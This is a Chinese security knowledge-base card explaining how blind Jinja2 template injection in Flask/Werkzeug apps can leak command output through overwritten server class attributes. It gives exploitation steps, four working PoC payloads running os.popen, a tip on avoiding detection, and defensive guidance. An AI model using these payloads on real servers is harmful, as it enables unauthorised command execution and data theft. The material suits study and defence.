---
id: web-python-ssti-werkzeug-server-class-attribute-status-header-errorpage-echo
title: Flask/Werkzeug 无回显 SSTI：setattr 篡改 WSGIRequestHandler 的 protocol_version/server_version/sys_version、异常类 description 与 Response.default_status，把命令输出带进状态行、Server 头、错误页和状态码
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-ssti-werkzeug-attribute-setattr-response-echo
tags:
- ssti
- jinja2
- flask
- werkzeug
- python
- no-echo
- exfiltration
- setattr
- response-hijack
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1101
  verified_at: '2026-12-13T01:28:17+08:00'
  notes: 已对照原文全文与19张图核对：protocol_version状态行、server_version/sys_version的Server头、InternalServerError/MethodNotAllowed description错误页、Response.default_status状态码四通道及latin-1编码base64约束均与原文截图一致；与wsgiref/Tornado卡为不同栈不同通道，related非重复；原文未给受影响版本，未设affected_versions
url: /docs/web/python/ssti/web-python-ssti-werkzeug-server-class-attribute-status-header-errorpage-echo/
draft: false
kb_aliases:
- Werkzeug 属性回显
- WSGIRequestHandler protocol_version 回显
- server_version Server 头回显
- InternalServerError description 回显
- Response.default_status 状态码回显
- Flask SSTI 无回显外带
---

## 一句话结论

Jinja2 模板注入可执行表达式、但渲染结果被吞掉（无回显）且目标由 Werkzeug 内置服务器（`app.run`/`run_simple`/`make_server`）提供服务时，可从 SSTI 对象图经 `sys.modules` 取到 `werkzeug.serving.WSGIRequestHandler`、`werkzeug.exceptions.*`、`werkzeug.wrappers.Response` 等类，用 `setattr` 把命令输出写进它们参与拼装 HTTP 响应的类属性——`protocol_version`（状态行）、`server_version`/`sys_version`（`Server:` 头）、异常类 `description`（错误页）、`default_status`（状态码）——下一个响应即把输出带回，实现无回显到有回显。

## 原理

- **响应报文由 handler 类的属性拼成**：Flask `app.run()` 最终走 `werkzeug.serving.run_simple() → make_server()`；`app.run` 默认 `threaded=True`，`make_server` 创建 `ThreadedWSGIServer`，其 `BaseWSGIServer.__init__` 在未指定 handler 时用默认 `WSGIRequestHandler`，并在多线程下把 `handler.protocol_version = "HTTP/1.1"`。HTTP 响应首行与公共头都由 `BaseHTTPRequestHandler.send_response()`/`send_response_only()` 用这些类属性格式化：状态行使用 `protocol_version`，`Server:` 头使用 `version_string() = server_version + " " + sys_version`。
- **属性即插即用，setattr 就能改**：`WSGIRequestHandler.server_version` 是 `@property` 返回 `f"Werkzeug/{__version__}"`，`sys_version` 是 `BaseHTTPRequestHandler` 的类属性 `"Python/" + sys.version...`。`setattr` 到类上会直接用字符串替换（对 property 是整体覆盖描述符），之后 `version_string()` 取到的就是命令输出；`protocol_version` 同理会出现在响应第一行。
- **错误页内容来自异常类属性**：`werkzeug.exceptions.InternalServerError`（500）、`MethodNotAllowed`（405）、`NotFound`（404）等类上带有 `code` 与 `description` 类属性，错误响应页面直接渲染 `description`；改掉它并在下一次请求触发对应状态码，输出就出现在错误页正文。
- **状态码也来自类属性**：`werkzeug.wrappers.Response.__init__` 在 `status is None` 时用 `self.default_status`（类属性，默认 200）；把它改成命令输出，响应状态行会带上该字符串。
- **对象图可达性**：SSTI 常规起手式已能拿到 `sys.modules`（如 `g.get["__globals__"].sys.modules`、`lipsum.__spec__.__init__.__globals__.sys.modules`、`url_for.__globals__`），Werkzeug 类作为已加载模块成员直接可取；`__builtins__.setattr` 用于赋值，`__import__('os').popen(...).read()` 取输出。
- **编码约束**：HTTP 状态行与头由 `send_header` 以 `latin-1, errors='strict'` 编码，命令输出含非 ASCII 字符时必须先 base64（如 `__import__('base64').b64encode(...).decode()`）再放进 `protocol_version`/`server_version`/`default_status`；错误页正文是 HTML，可直接承载 UTF-8 输出。
- **类属性是进程级全局**：改一次对所有后续请求生效，直到进程重启——可当作持续的“无回显转有回显”通道使用（原文以“内存马”相称，实质是响应生成属性的持久污染，不是注册路由的 webshell）。

## 触发条件

- 存在可执行表达式的 Jinja2 SSTI（`render_template_string` 等，非 `SandboxedEnvironment`），且渲染结果不回显或只返回固定内容。
- 目标由 Werkzeug 系服务器提供服务（`app.run`、`werkzeug.serving.run_simple`、`make_server`），进程内已加载 `werkzeug.serving`；gunicorn/uWSGI 部署时这些类不存在，需换其他回显通道。
- `__builtins__`（含 `setattr`、`__import__`）在对象图中可达；命令执行原语可用（`os.popen` 等）。
- 请求路径能触发目标状态码（错误页通道需要主动制造 500/405/404）。

## 利用步骤

1. 确认 SSTI 可执行任意表达式，并确认服务端是 Werkzeug（响应头 `Server: Werkzeug/x.y.z Python/x.y.z`）。
2. 取 handler 类与 setattr：`sys.modules.werkzeug.serving.WSGIRequestHandler`；`__builtins__.setattr`。
3. 状态行回显：`setattr(WSGIRequestHandler, "protocol_version", popen('whoami').read())`，下一次响应首行变成 `<输出> 200 OK`。
4. `Server:` 头回显：`setattr(WSGIRequestHandler, "server_version", 输出)` 或 `"sys_version"`，下一次响应 `Server:` 头即输出（注意 property 被字符串覆盖）。
5. 错误页回显：`setattr(werkzeug.exceptions.InternalServerError, "description", 输出)` 后触发 500；同理改 `MethodNotAllowed`（405）或 `NotFound`（404）并在下一次请求制造对应状态码。
6. 状态码回显：`setattr(werkzeug.wrappers.Response, "default_status", base64(输出))`，下一次响应状态行带上该值；非 ASCII 必须先 base64。
7. 之后正常访问业务路由即可持续从对应位置读取输出；更换命令重复设置属性即可。

## PoC

```jinja2
{# 状态行回显：改 protocol_version #}
{{lipsum.__globals__.__builtins__.setattr(g.get["__globals__"].sys.modules.werkzeug.serving.WSGIRequestHandler,"protocol_version",lipsum.__globals__.__builtins__.__import__('os').popen('whoami').read())}}
```

```jinja2
{# Server 头回显：改 server_version / sys_version #}
{{lipsum.__globals__.__builtins__.setattr(lipsum.__spec__.__init__.__globals__.sys.modules.werkzeug.serving.WSGIRequestHandler,"server_version",lipsum.__globals__.__builtins__.__import__('os').popen('whoami').read())}}
```

```jinja2
{# 错误页回显：改异常类 description，再触发 500/405/404 #}
{{url_for.__globals__.__builtins__['setattr'](url_for.__globals__.__builtins__['__import__']('sys').modules.werkzeug.exceptions.InternalServerError,'description',url_for.__globals__.__builtins__['__import__']('os').popen('id').read())}}
```

```jinja2
{# 状态码回显：非 ASCII 输出先 base64 #}
{{url_for.__globals__.__builtins__['setattr'](lipsum.__spec__.__init__.__globals__.sys.modules.werkzeug.wrappers.Response,'default_status',url_for.__globals__.__builtins__['__import__']('base64').b64encode(url_for.__globals__.__builtins__['__import__']('os').popen('whoami').read().encode()).decode())}}
```

说明：`g.get["__globals__"]`、`lipsum.__spec__.__init__.__globals__`、`url_for.__globals__` 为等价的取 `sys` 入口，按目标上下文可达性选用；`sys.modules.werkzeug...` 亦可由 `g.get["__globals__"].sys.modules` 拼出。

## 变体与关联

- 同思想在 wsgiref/Pyramid 栈的版本见 [[web-python-ssti-wsgiref-handler-attribute-response-hijack]]：覆盖 `wsgiref.simple_server.ServerHandler.http_version/server_software` 与 `BaseHandler.error_body`、Pyramid `HTTPNotFound.explanation`；本卡是 Werkzeug 栈的对应通道集，并补充了异常类 `description` 与 `Response.default_status` 两个落点。
- 黑名单场景下 `server_version` 作为最终外带步骤的用法见 [[web-python-ssti-jinja2-range-random-char-reconstruct-config-staging]]；本卡给出该通道及同类属性为何生效的完整机制。
- 其他无回显外带路线：HTTP 带外 [[web-python-ssti-jinja2-blind-curl-oob-exfil]]、动态注册回显路由 [[web-python-ssti-jinja2-blind-exec-hex-route-backdoor]]、写文件回读 [[web-python-ssti-jinja2-noecho-flag-write-into-source]]；本卡的优势是无需二次请求读文件、无需目录可写，只需正常再访问一次。
- 边界与取舍：仅限 Werkzeug 系服务器；状态行/头部受 latin-1 严格编码约束必须 base64；改 `protocol_version`/`default_status` 会破坏状态行合法性，可能被代理或日志侧发现，生产环境优先选错误页 `description` 或 `Server` 头；进程重启后污染失效（内存级持久）。
- 原文以“内存马”为题，实际内容是上述类属性持久污染形成的回显通道，未涉及注册路由或驻留代码执行入口，按回显手法建卡。

## 检测与防御

- **修复**：不将用户输入当模板（`render_template_string`/`from_string`）；必须动态渲染时用 `SandboxedEnvironment`，移除或限制 `attr`、`__globals__`、`__builtins__` 可达路径与模板上下文中的 `lipsum`、`url_for`、`config` 等跳板全局。
- **检测**：请求体中出现 `setattr`、`sys.modules`、`werkzeug.serving`、`werkzeug.exceptions`、`default_status`、`b64encode` 等关键字组合；响应 `Server:` 头、状态行或错误页出现命令输出、base64 长串或异常内容；同一进程内响应头从标准 `Werkzeug/x Python/x` 突变为业务无关字符串。类属性污染不落盘、重启即恢复，可作为排查特征。
- **加固**：生产不使用 Werkzeug 开发服务器，改由 gunicorn/uWSGI 托管（同时移除该类回显面，但 SSTI 本身仍需修复）；WAF 对模板关键字与请求参数中的组合式 payload 一并检测；错误页统一为静态文案，避免运行期可变类属性直接渲染。
